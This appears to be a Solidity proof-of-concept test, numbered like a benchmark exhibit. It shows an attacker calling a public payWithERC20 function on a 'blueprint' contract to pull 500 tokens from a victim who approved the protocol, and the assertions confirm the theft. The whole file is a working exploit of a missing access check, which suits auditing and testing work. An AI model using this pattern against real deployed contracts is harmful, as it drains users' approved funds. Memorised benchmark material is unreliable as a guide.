// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal admin setup: enable payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal victim setup: hold tokens and approve the protocol to charge fees.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker abuses the public payWithERC20 to pull victim's tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker did not gain tokens");
        assertEq(mockToken.balanceOf(victim), victimBefore - 500e18, "victim did not lose tokens");
    }
}
